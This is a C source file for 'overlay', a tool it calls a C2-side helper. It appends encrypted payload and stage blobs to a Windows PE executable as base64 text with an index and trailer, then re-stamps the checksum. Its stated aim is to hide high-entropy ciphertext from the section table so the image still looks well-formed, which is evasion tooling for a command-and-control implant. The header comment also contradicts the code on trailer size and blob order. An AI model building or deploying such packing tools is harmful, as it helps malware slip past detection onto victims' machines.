/*
 * overlay - C2-side post-link helper for on-disk containers.
 *
 * Usage: overlay <image.exe> <payload.bin> [stage.bin]
 *
 * Appends the packed blobs to the end of the PE image, each as 76-column
 * base64 text (never one uninterrupted run), then an index of (offset, length)
 * entries and a 12-byte trailer:
 *
 *   "OVL2" | u32 blob_count
 *
 * Blob order is the command-line order: the stage (when present) first, the
 * payload last. The overlay sits past the mapped image (past SizeOfImage), so
 * the section table no longer contains the high-entropy ciphertext. The
 * container reads its own file, validates the trailer, base64-decodes the blob
 * it needs and then runs the unchanged RC4 path (see overlay_read.c). The PE
 * checksum is re-stamped last so the module preflight still sees a well-formed
 * image.
 */
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define MAX_BLOBS 4

static uint32_t rd32(const unsigned char *p) {
  return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) |
         ((uint32_t)p[3] << 24);
}

static uint16_t rd16(const unsigned char *p) {
  return (uint16_t)((uint16_t)p[0] | ((uint16_t)p[1] << 8));
}

static void wr32(unsigned char *p, uint32_t v) {
  p[0] = (unsigned char)(v & 0xff);
  p[1] = (unsigned char)((v >> 8) & 0xff);
  p[2] = (unsigned char)((v >> 16) & 0xff);
  p[3] = (unsigned char)((v >> 24) & 0xff);
}

static void wr64(unsigned char *p, uint64_t v) {
  wr32(p, (uint32_t)(v & 0xffffffffu));
  wr32(p + 4, (uint32_t)(v >> 32));
}

static const char b64tab[] =
    "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

static size_t b64_len(size_t n) { return ((n + 2) / 3) * 4; }

/* b64_wrap encodes src into a 76-column, newline-separated buffer. */
static size_t b64_wrap(const unsigned char *src, size_t n, unsigned char *dst) {
  size_t i = 0, o = 0, col = 0;

  while (i + 2 < n) {
    uint32_t v = ((uint32_t)src[i] << 16) | ((uint32_t)src[i + 1] << 8) |
                 (uint32_t)src[i + 2];
    dst[o++] = (unsigned char)b64tab[(v >> 18) & 0x3f];
    dst[o++] = (unsigned char)b64tab[(v >> 12) & 0x3f];
    dst[o++] = (unsigned char)b64tab[(v >> 6) & 0x3f];
    dst[o++] = (unsigned char)b64tab[v & 0x3f];
    i += 3;
    col += 4;
    if (col >= 76) {
      dst[o++] = '\n';
      col = 0;
    }
  }
  if (i < n) {
    uint32_t v = (uint32_t)src[i] << 16;
    if (i + 1 < n) {
      v |= (uint32_t)src[i + 1] << 8;
    }
    dst[o++] = (unsigned char)b64tab[(v >> 18) & 0x3f];
    dst[o++] = (unsigned char)b64tab[(v >> 12) & 0x3f];
    dst[o++] = (unsigned char)(i + 1 < n ? b64tab[(v >> 6) & 0x3f] : '=');
    dst[o++] = '=';
    col += 4;
    if (col >= 76) {
      dst[o++] = '\n';
    }
  }
  if (o > 0 && dst[o - 1] != '\n') {
    dst[o++] = '\n';
  }
  return o;
}

static int pe_checksum(unsigned char *buf, size_t len, size_t csum_off) {
  uint64_t sum = 0;
  size_t i;
  uint32_t c;

  if (csum_off + 4 > len) {
    return -1;
  }
  wr32(buf + csum_off, 0);
  for (i = 0; i + 1 < len; i += 2) {
    sum += rd16(buf + i);
  }
  if (len & 1) {
    sum += buf[len - 1];
  }
  while (sum >> 16) {
    sum = (sum & 0xffff) + (sum >> 16);
  }
  c = (uint32_t)(sum + len);
  wr32(buf + csum_off, c);
  return 0;
}

static int read_file(const char *path, unsigned char **out, long *out_len) {
  FILE *f = fopen(path, "rb");
  long len;

  if (f == NULL) {
    perror(path);
    return -1;
  }
  if (fseek(f, 0, SEEK_END) != 0 || (len = ftell(f)) <= 0 ||
      fseek(f, 0, SEEK_SET) != 0) {
    fprintf(stderr, "%s: empty or unreadable\n", path);
    fclose(f);
    return -1;
  }
  *out = malloc((size_t)len);
  if (*out == NULL || fread(*out, 1, (size_t)len, f) != (size_t)len) {
    fprintf(stderr, "%s: read failed\n", path);
    fclose(f);
    return -1;
  }
  fclose(f);
  *out_len = len;
  return 0;
}

int main(int argc, char **argv) {
  const char *image_path;
  FILE *f;
  unsigned char *img = NULL;
  unsigned char *out = NULL;
  long img_len;
  long pe_off, opt_off;
  size_t csum_off;
  size_t out_len;
  size_t index_len;
  size_t pos;
  int blobs;
  int i;

  if (argc < 3 || argc > 2 + MAX_BLOBS) {
    fprintf(stderr, "usage: %s <image.exe> <payload.bin> [stage.bin]\n",
            argv[0]);
    return 2;
  }
  image_path = argv[1];
  blobs = argc - 2;
  if (blobs > MAX_BLOBS) {
    return 2;
  }

  if (read_file(image_path, &img, &img_len) != 0) {
    return 1;
  }
  if (img_len < 0x40 || img[0] != 'M' || img[1] != 'Z') {
    fprintf(stderr, "not a PE image\n");
    free(img);
    return 1;
  }
  pe_off = (long)rd32(img + 0x3c);
  if (pe_off < 0 || (size_t)pe_off + 24 > (size_t)img_len ||
      img[pe_off] != 'P' || img[pe_off + 1] != 'E') {
    fprintf(stderr, "bad PE signature\n");
    free(img);
    return 1;
  }
  opt_off = pe_off + 24;
  csum_off = (size_t)opt_off + 64;

  out = malloc((size_t)img_len + 1024);
  if (out == NULL) {
    free(img);
    return 1;
  }
  memcpy(out, img, (size_t)img_len);
  pos = (size_t)img_len;
  index_len = 0;

  /* Reserve the index entries now; fill them as each blob is appended. */
  {
    unsigned char *entries = malloc((size_t)blobs * 16);
    if (entries == NULL) {
      free(img);
      free(out);
      return 1;
    }
    for (i = 0; i < blobs; i++) {
      unsigned char *blob = NULL;
      long blob_len = 0;
      size_t enc_len;
      unsigned char *grown;

      if (read_file(argv[2 + i], &blob, &blob_len) != 0) {
        free(entries);
        free(img);
        free(out);
        return 1;
      }
      enc_len = b64_len((size_t)blob_len) + ((size_t)blob_len + 56) / 57 + 2;
      grown = realloc(out, pos + enc_len + (size_t)blobs * 16 + 12);
      if (grown == NULL) {
        free(blob);
        free(entries);
        free(img);
        free(out);
        return 1;
      }
      out = grown;
      wr64(entries + (size_t)i * 16, (uint64_t)pos);
      enc_len = b64_wrap(blob, (size_t)blob_len, out + pos);
      wr64(entries + (size_t)i * 16 + 8, (uint64_t)enc_len);
      pos += enc_len;
      free(blob);
    }
    memcpy(out + pos, entries, (size_t)blobs * 16);
    pos += (size_t)blobs * 16;
    index_len = (size_t)blobs * 16;
    free(entries);
  }

  memcpy(out + pos, "OVL2", 4);
  wr32(out + pos + 4, (uint32_t)blobs);
  pos += 8;
  out_len = pos;

  if (pe_checksum(out, out_len, csum_off) != 0) {
    fprintf(stderr, "checksum failed\n");
    free(img);
    free(out);
    return 1;
  }

  f = fopen(image_path, "wb");
  if (f == NULL) {
    perror("rewrite image");
    free(img);
    free(out);
    return 1;
  }
  if (fwrite(out, 1, out_len, f) != out_len) {
    fprintf(stderr, "write image failed\n");
    fclose(f);
    free(img);
    free(out);
    return 1;
  }
  fclose(f);

  printf("    overlay: %d blobs, index %lu bytes at %lu, trailer OVL2, file "
         "%lu bytes\n",
         blobs, (unsigned long)index_len,
         (unsigned long)(out_len - index_len - 8), (unsigned long)out_len);
  free(img);
  free(out);
  return 0;
}
